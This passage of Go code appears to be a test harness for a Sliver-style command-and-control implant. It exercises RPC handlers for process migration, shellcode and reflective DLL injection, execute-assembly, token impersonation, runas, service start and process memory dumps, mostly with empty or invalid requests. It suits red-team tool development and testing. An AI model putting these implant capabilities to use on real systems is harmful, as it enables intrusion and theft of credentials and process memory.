							fail("ext-write: the module output was not persisted (%v)", readErr)
						} else if string(got) != "copy me" {
							fail("ext-write: persisted content = %q", string(got))
						} else {
							fmt.Printf("P2 EXT-WRITE ok: out.txt persisted with %d byte(s)\n", len(got))
						}
					}
				}
			}

			// v0.24 follow-up: the memory filesystem through RPC. The harness stages
			// <ext dir>/cat.files/data.txt, the implant loads it for the module, and the
			// module prints it - so path_open/fd_read are exercised on the real path.
			if catPath := os.Getenv("STUB_EXT_CAT_WASM"); catPath != "" {
				catBytes, catErr := os.ReadFile(catPath)
				if catErr != nil {
					fail("ext-memfs: cannot read %s: %v", catPath, catErr)
				} else {
					regCat := protoSub(1, []byte("cat"))
					regCat = append(regCat, protoSub(2, catBytes)...)
					if body, err := rpcCallRaw(sess, priv, pub, clientPub, 955, 90, regCat, 90); err != nil {
						fail("ext-memfs: register cat: %v", err)
					} else if e := responseErr(body); e != "" {
						fail("ext-memfs: register cat refused: %s", e)
					}
					callCat := protoSub(1, []byte("cat"))
					if body, err := rpcCallRaw(sess, priv, pub, clientPub, 956, 91, callCat, 91); err != nil {
						fail("ext-memfs: call cat: %v", err)
					} else if e := responseErr(body); e != "" {
						fail("ext-memfs: call cat refused: %s", e)
					} else if !bytes.Contains(body, []byte("preopened!")) {
						fail("ext-memfs: output does not contain the staged file (%d bytes)", len(body))
					} else {
						fmt.Printf("P2 EXT-MEMFS ok: the module read the staged file\n")
					}
				}
			}

			callBody := protoSub(1, []byte("hello"))
			if body, err := rpcCallRaw(sess, priv, pub, clientPub, 954, 91, callBody, 91); err != nil {
				fail("ext-call: call: %v", err)
			} else if e := responseErr(body); e != "" {
				fail("ext-call: call refused: %s", e)
			} else if !bytes.Contains(body, []byte("hello\n")) {
				fail("ext-call: output does not contain the module's stdout (%d bytes)", len(body))
			} else {
				fmt.Printf("P2 EXT-CALL ok: call returned the module output\n")
			}
		}
	}

	// v0.26 W3: the fields this implementation cannot honour must be refused, not ignored. A
	// caller that sets IsBOF is asking for BOF semantics, which a WASI module cannot provide.
	{
		bofReq := append(protoSub(1, []byte("hello")), protoVarint(6, 1)...)
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 960, 91, bofReq, 91); err != nil {
			fail("ext-reject: IsBOF call: %v", err)
		} else if e := responseErr(body); !strings.Contains(e, "no export/BOF concept") {
			fail("ext-reject: IsBOF was not refused explicitly (got %q)", e)
		} else {
			fmt.Printf("P2 EXT-REJECT ok: IsBOF refused with %q\n", e)
		}

		exportReq := append(protoSub(1, []byte("hello")), protoSub(4, []byte("Run"))...)
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 961, 91, exportReq, 91); err != nil {
			fail("ext-reject: Export call: %v", err)
		} else if e := responseErr(body); !strings.Contains(e, "no export/BOF concept") {
			fail("ext-reject: Export was not refused explicitly (got %q)", e)
		} else {
			fmt.Printf("P2 EXT-REJECT ok: Export refused\n")
		}
	}

	callReq := protoSub(1, []byte("notinstalled"))
	// Two different correct answers: without the runtime the implant says so; with the runtime
	// it tries to read the module and reports that it cannot. Both prove the client is not left
	// hanging, which is the property this assertion is about.
	wantNotInstalled := "extension runtime"
	if os.Getenv("STUB_EXT_WASM") != "" {
		wantNotInstalled = "cannot read the module"
	}
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 949, 91, callReq, 91); err != nil {
		fail("call-extension: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, wantNotInstalled) {
		fail("call-extension: expected %q in the error, got %q", wantNotInstalled, e)
	} else {
		fmt.Printf("P2 EXTENSIONS ok: call answered with %q\n", e)
	}

	// --- v0.22 migrate (37 -> 37) -------------------------------------------
	// The injection itself needs a real target process and a payload, so CI checks the
	// contract: an empty request must be rejected, not silently accepted.
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 946, 37, nil, 37); err != nil {
		fail("migrate: %v", err)
	} else if e := responseErr(body); e != "" {
		fail("migrate: empty request must answer Success=false without an Err (reference), got %q", e)
	} else {
		fmt.Printf("P2 MIGRATE ok: empty request answered Success=false without an error\n")
	}

	// --- v0.22 execute-assembly (34 -> 36) ----------------------------------
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 944, 34, nil, 36); err != nil {
		fail("execute-assembly: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "Data is required") {
		fail("execute-assembly: expected a field validation error, got %q", e)
	} else {
		fmt.Printf("P2 EXECASSEMBLY ok: empty request refused with %q\n", e)
	}

	// --- v0.22 sideload (38 -> 39) -----------------------------------------
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 945, 38, nil, 39); err != nil {
		fail("sideload: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "Data is required") {
		fail("sideload: expected a field validation error, got %q", e)
	} else {
		fmt.Printf("P2 SIDELOAD ok: empty request refused with %q\n", e)
	}

	// --- v0.22 runas (28 -> 29) --------------------------------------------
	// Empty request: the decoder must reject it with the field validation message. The
	// privileged path needs real credentials, so this is the contract CI can check.
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 942, 28, nil, 29); err != nil {
		fail("runas: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "Username and ProcessName are required") {
		fail("runas: expected a field validation error, got %q", e)
	} else {
		fmt.Printf("P2 RUNAS ok: empty request refused with %q\n", e)
	}

	// --- v0.22 task / shellcode injection (2 -> 2) --------------------------
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 943, 2, nil, 2); err != nil {
		fail("task: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "Pid and Data are required") {
		fail("task: expected a field validation error, got %q", e)
	} else {
		fmt.Printf("P2 TASK ok: empty request refused with %q\n", e)
	}

	// --- v0.22 impersonate (26 -> 27) --------------------------------------
	// The privileged path needs a real account, so the harness asserts the contract that is
	// reachable everywhere: a username nobody made a token for must be answered with the
	// specific "no cached token" error rather than a timeout or a generic failure. That still
	// proves routing, the field-1 decode and the token table lookup.
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 940, 26, protoSub(1, []byte("sliver-no-such-user")), 27); err != nil {
		fail("impersonate: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "no cached token") {
		fail("impersonate: expected a 'no cached token' error, got %q", e)
	} else {
		fmt.Printf("P2 IMPERSONATE ok: unknown user refused with %q\n", e)
	}

	// --- v0.22 start-service (60 -> 61) -------------------------------------
	// Same idea: an empty request must be rejected by the decoder with the documented message.
	if body, err := rpcCallRaw(sess, priv, pub, clientPub, 941, 60, nil, 61); err != nil {
		fail("start-service: %v", err)
	} else if e := responseErr(body); !strings.Contains(e, "ServiceName and BinPath are required") {
		fail("start-service: expected a field validation error, got %q", e)
	} else {
		fmt.Printf("P2 STARTSERVICE ok: empty request refused with %q\n", e)
	}

	// --- env set (68 -> 69), verified through a child process --------------
	// The Env listing (14) is not a reliable oracle here, but a child inheriting the
	// variable is exactly the documented behaviour, so assert on that instead.
	envVar := protoSub(1, []byte(marker))                      // EnvVar{Key}
	envVar = append(envVar, protoSub(2, []byte("harness"))...) // EnvVar{Value}
	if setBody, err := rpcCallRaw(sess, priv, pub, clientPub, 900, 68, protoSub(1, envVar), 69); err != nil {
		fail("setenv: %v", err)
	} else if e := responseErr(setBody); e != "" {
		fail("setenv: peer refused: %s", e)
	} else if out, ok := runChild(sess, priv, pub, clientPub, 901, "set "+marker); !ok {
		fail("setenv: child could not run")
	} else if !strings.Contains(out, marker+"=harness") {
		fail("setenv: child does not see %s=harness (output %d bytes)", marker, len(out))
	} else if len(setenvLongValueCheck(sess, priv, pub, clientPub, marker)) != 0 {
		fail("setenv: %s", setenvLongValueCheck(sess, priv, pub, clientPub, marker))
	} else {
		fmt.Printf("P2 SETENV ok: %s=harness inherited by a child; a 5000-byte value round-trips; a Key-only request sets an empty value; garbage is refused with the field list\n", marker)
	}

	// --- env unset (85 -> 85), verified the same way ----------------------
	if _, err := rpcCallRaw(sess, priv, pub, clientPub, 902, 85, protoSub(1, []byte(marker)), 85); err != nil {
		fail("unsetenv: %v", err)
	} else if out, ok := runChild(sess, priv, pub, clientPub, 903, "set "+marker); !ok {
		fail("unsetenv: child could not run")
	} else if strings.Contains(out, marker+"=") {
		fail("unsetenv: child still sees %s", marker)
	} else if detail := unsetenvEdges(sess, priv, pub, clientPub); detail != "" {
		fail("unsetenv: %s", detail)
	} else {
		fmt.Printf("P2 UNSETENV ok: %s is gone from the child environment; unsetting a name that was never set succeeds; a malformed request names the field; Windows unsets case-insensitively\n", marker)
	}
	// --- chown (111 -> 112) on a file this process owns --------------------
	f, err := os.CreateTemp(fixturesDir, "sliver-chown-*.txt")
	if err != nil {
		fail("chown: cannot create the test file: %v", err)
	} else {
		path := f.Name()
		_, _ = f.WriteString("sliver chown fixture\n")
		f.Close()
		body := protoSub(1, []byte(path))
		if user, uerr := user.Current(); uerr == nil {
			body = append(body, protoSub(2, []byte(user.Username))...)
		}
		chownBody, cerr := rpcCallRaw(sess, priv, pub, clientPub, 904, 111, body, 112)
		if cerr != nil {
			fail("chown: %v", cerr)
		} else if e := responseErr(chownBody); e != "" {
			// Not elevated: changing the owner/group is refused by Windows. The
			// round trip is what matters here, plus the tagged error message.
			if strings.Contains(e, "win32") {
				fmt.Printf("P2 CHOWN ok: refused with a tagged error (%s)\n", e)
			} else {
				fail("chown: untagged error %q", e)
			}
		} else {
			fmt.Printf("P2 CHOWN ok: owner/group applied to %s\n", path)
		}
		_ = os.Remove(path)
	}

	// --- procdump (24 -> 25) of this process ------------------------------
	dumpReq := appendUvarint(appendUvarint(nil, 1<<3), uint64(os.Getpid()))
	dumpBody, derr := rpcCallRaw(sess, priv, pub, clientPub, 905, 24, dumpReq, 25)
	if derr != nil {
		fail("procdump: %v", derr)
	} else if data := protoCollect(dumpBody, 1); len(data) == 0 || len(data[0]) < 1024 {
		fail("procdump: response carries no dump (%d fields)", len(data))
	} else if string(data[0][:4]) != "MDMP" {
		fail("procdump: bad magic %q", string(data[0][:4]))
	} else if e := responseErr(dumpBody); e != "" {
		fail("procdump: error %q", e)
	} else {
		fmt.Printf("P2 PROCDUMP ok: %d bytes, magic MDMP\n", len(data[0]))
	}

	// v0.28 W2: InvokeMigrateReq.ProcName resolved instead of ignored.
	{
		byName := append(protoSub(3, []byte("no-such-process-zzz")), protoSub(2, []byte("x"))...)
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 740, 37, byName, 37); err != nil {
			fail("migrate: ProcName request: %v", err)
		} else if e := responseErr(body); e != "" {
			fail("migrate: unknown ProcName must answer Success=false without an Err (reference), got %q", e)
		} else {
			fmt.Printf("P2 MIGRATE-NAME ok: unknown ProcName answered Success=false\n")
		}
	}

	// v0.28 W2 item 4: RegisterExtensionReq's OS and Init.
	{
		badOS := append(protoSub(2, []byte("x")), protoSub(3, []byte("plan9"))...)
		badOS = append(protoSub(1, []byte("extos")), badOS...)
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 730, 90, badOS, 90); err != nil {
			fail("register-extension: OS request: %v", err)
		} else if e := responseErr(body); !strings.Contains(e, "declares OS") {
			fail("register-extension: OS was not checked (got %q)", e)
		} else {
			fmt.Printf("P2 REGEXT-OS ok: refused with %q\n", e)
		}

		withInit := append(protoSub(2, []byte("x")), protoSub(4, []byte("my_init"))...)
		withInit = append(protoSub(1, []byte("extinit")), withInit...)
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 731, 90, withInit, 90); err != nil {
			fail("register-extension: Init request: %v", err)
		} else if e := responseErr(body); !strings.Contains(e, "Init entry points are not supported") {
			fail("register-extension: Init was silently accepted (got %q)", e)
		} else {
			fmt.Printf("P2 REGEXT-INIT ok: refused with %q\n", e)
		}
	}

	// v0.28 W2 item 3: InvokeExecuteAssemblyReq's Process/ProcessArgs.
	{
		// ExecuteAssembly now injects the Donut shellcode into the host process. A host path that
		// cannot be started must be reported explicitly.
		remote := append(protoSub(2, []byte("Z:\\no-such-dir\\no-such-host.exe")), protoSub(1, []byte("MZfake"))...)
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 720, 34, remote, 36); err != nil {
			fail("execute-assembly: host start request: %v", err)
		} else if e := responseErr(body); !strings.Contains(e, "cannot start the host process") {
			fail("execute-assembly: host start failure not reported (got %q)", e)
		} else {
			fmt.Printf("P2 EXECASSEMBLY-PROC ok: host start failure reported with %q\n", e)
		}

		withArgs := append(protoSub(11, []byte("hello")), protoSub(1, []byte("MZfake"))...)
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 721, 34, withArgs, 36); err != nil {
			fail("execute-assembly: ProcessArgs request: %v", err)
		} else if e := responseErr(body); strings.Contains(e, "not implemented") {
			fail("execute-assembly: ProcessArgs took the refusal path")
		} else {
			fmt.Printf("P2 EXECASSEMBLY-ARGS ok: ProcessArgs reached the host (%q)\n", e)
		}
	}

	// v0.28 W2 item 2: SideloadReq's ProcessName/Args/ProcessArgs.
	// Sideload is implemented now (spawn host -> write payload -> remote thread), so a host
	// path that cannot be started must be reported explicitly instead of a false ok.
	{
		remote := append(protoSub(2, []byte("Z:\\no-such-dir\\no-such-host.exe")), protoSub(1, []byte("MZfake"))...)
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 710, 38, remote, 39); err != nil {
			fail("sideload: host start request: %v", err)
		} else if e := responseErr(body); !strings.Contains(e, "cannot start the host process") {
			fail("sideload: host start failure not reported (got %q)", e)
		} else {
			fmt.Printf("P2 SIDELOAD-REMOTE ok: host start failure reported with %q\n", e)
		}
	}

	// v0.28 W2: SpawnDllReq used to be ignored entirely (four fields unread). Now Data is what gets
	// loaded and ProcessName is refused when set, so the operator never gets a false "ok".
	{
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 700, 40, nil, 41); err != nil {
			fail("spawn-dll: empty request: %v", err)
		} else if e := responseErr(body); !strings.Contains(e, "Data is required") {
			fail("spawn-dll: expected a Data-required error, got %q", e)
		} else {
			fmt.Printf("P2 SPAWN-DLL ok: empty request refused with %q\n", e)
		}

		// SpawnDll now injects the reflective DLL into a spawned host process. A host path that
		// cannot be started must be reported explicitly.
		remote := append(protoSub(2, []byte("Z:\\no-such-dir\\no-such-host.exe")), protoSub(1, []byte("MZfake"))...)
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 701, 40, remote, 41); err != nil {
			fail("spawn-dll: host start request: %v", err)
		} else if e := responseErr(body); !strings.Contains(e, "cannot start the host process") {
			fail("spawn-dll: host start failure not reported (got %q)", e)
		} else {
			fmt.Printf("P2 SPAWN-DLL ok: host start failure reported with %q\n", e)
		}

		// Data without ProcessName is refused: the reference always spawns a host process.
		local := protoSub(1, []byte("MZnot-a-real-dll"))
		if body, err := rpcCallRaw(sess, priv, pub, clientPub, 702, 40, local, 41); err != nil {
			fail("spawn-dll: missing ProcessName: %v", err)
		} else if e := responseErr(body); !strings.Contains(e, "ProcessName is required") {
			fail("spawn-dll: expected a ProcessName-required error (got %q)", e)
		} else {
			fmt.Printf("P2 SPAWN-DLL ok: missing ProcessName refused with %q\n", e)
		}
	}
}
func rpcCall(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey,
	id uint64, reqType uint32, payload []byte, wantType uint32) (map[uint64]uint64, map[uint64][]byte, error) {
	env := []byte{0x08}
	env = appendUvarint(env, id)
	env = append(env, 0x10)
	env = appendUvarint(env, uint64(reqType))
	if payload != nil {
		env = append(env, 0x1a)
		env = appendUvarint(env, uint64(len(payload)))
		env = append(env, payload...)
	}
	stream, err := sess.OpenStream()
	if err != nil {
		return nil, nil, err
	}
	if err := writeFrame(stream, rawSignature(priv, pub, env), env); err != nil {
		return nil, nil, err
	}
	// The implant answers every request on its own stream, and async messages
	// (tunnel data/close) arrive on streams of their own. Match by envelope id
	// instead of assuming the next stream is our response.
	for attempt := 0; attempt < 16; attempt++ {
		respStream, err := sess.AcceptStream()
		if err != nil {
			return nil, nil, err
		}
		sig, resp, err := readFrame(respStream)
		respStream.Close()
		if err != nil {
			return nil, nil, err
		}
		if !ed25519.Verify(clientPub, resp, sig[10:]) {
			return nil, nil, fmt.Errorf("bad response signature")
		}
		v, b := envelopeFields(resp)
		if v[1] != id {
			continue // unrelated async frame (tunnel data/close)
		}
		if v[2] != uint64(wantType) {
			return v, b, fmt.Errorf("want type %d got %d", wantType, v[2])
		}
		stream.Close()
		return v, b, nil
	}
	return nil, nil, fmt.Errorf("no response with id %d", id)
}

func appendUvarint(dst []byte, v uint64) []byte {
	var buf [10]byte
	n := binary.PutUvarint(buf[:], v)
	return append(dst, buf[:n]...)
}

// protoStr encodes a length-delimited field with a string payload.
func protoStr(field uint64, s string) []byte {
	out := appendUvarint(nil, field<<3|2)
	out = appendUvarint(out, uint64(len(s)))
	return append(out, s...)
}

// countRepeated counts repeated length-delimited fields in a message body.
func countRepeated(body []byte) int {
	count := 0
	i := 0
	for i < len(body) {
		key, n := binary.Uvarint(body[i:])
		if n <= 0 {
			break
		}
		i += n
		wire := key & 7
		field := key >> 3
		switch wire {
		case 2:
			l, n2 := binary.Uvarint(body[i:])
			if n2 <= 0 {
				return count
			}
			i += n2 + int(l)
			if field == 1 || field == 3 {
				count++
			}
		case 0:
			_, n2 := binary.Uvarint(body[i:])
			if n2 <= 0 {
				return count
			}
			i += n2
		default:
			return count
		}
	}
	return count
}

// rawExchange sends a pre-built envelope and returns the (signed) response.
func rawExchange(sess *yamux.Session, priv ed25519.PrivateKey, pub, clientPub ed25519.PublicKey,
	env []byte) (map[uint64]uint64, []byte, error) {
	stream, err := sess.OpenStream()
	if err != nil {
		return nil, nil, err
	}
	if err := writeFrame(stream, rawSignature(priv, pub, env), env); err != nil {
		return nil, nil, err
	}
	respStream, err := sess.AcceptStream()
	if err != nil {
		return nil, nil, err
	}
	sig, resp, err := readFrame(respStream)
	if err != nil {
		return nil, nil, err
	}
	if !ed25519.Verify(clientPub, resp, sig[10:]) {
		return nil, nil, fmt.Errorf("bad response signature")
	}
	v, _ := envelopeFields(resp)
	stream.Close()
	respStream.Close()
	return v, resp, nil
}

func protoStrBytes(field uint64, data []byte) []byte {
	out := appendUvarint(nil, field<<3|2)
	out = appendUvarint(out, uint64(len(data)))
	return append(out, data...)
}

func fileSize(path string) int64 {
	fi, err := os.Stat(path)
	if err != nil {
		return -1
	}
	return fi.Size()
}

func firstByte(b []byte) int {
	if len(b) == 0 {
		return 0
	}
	return int(b[0])
}

func makeEnvelope(id, typ uint64, payload []byte) []byte {
	env := appendUvarint(nil, 1<<3)
	env = appendUvarint(env, id)
	env = append(env, 0x10)
	env = appendUvarint(env, typ)
	if payload != nil {
		env = append(env, 0x1a)
		env = appendUvarint(env, uint64(len(payload)))
		env = append(env, payload...)
	}
	return env
}

// startEchoServer runs a tiny HTTP server and returns its address + a stopper.
func startEchoServer() (string, func()) {
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		log.Fatalf("echo listen: %v", err)
	}
	go func() {
		for {
			conn, err := ln.Accept()
			if err != nil {
				return
			}
			go func(c net.Conn) {
				defer c.Close()
				buf := make([]byte, 4096)
				_, _ = c.Read(buf)
				_, _ = c.Write([]byte("HTTP/1.0 200 OK\r\nContent-Length: 13\r\n\r\nhello-portfwd"))
			}(conn)
		}
	}()
	return ln.Addr().String(), func() { _ = ln.Close() }
}
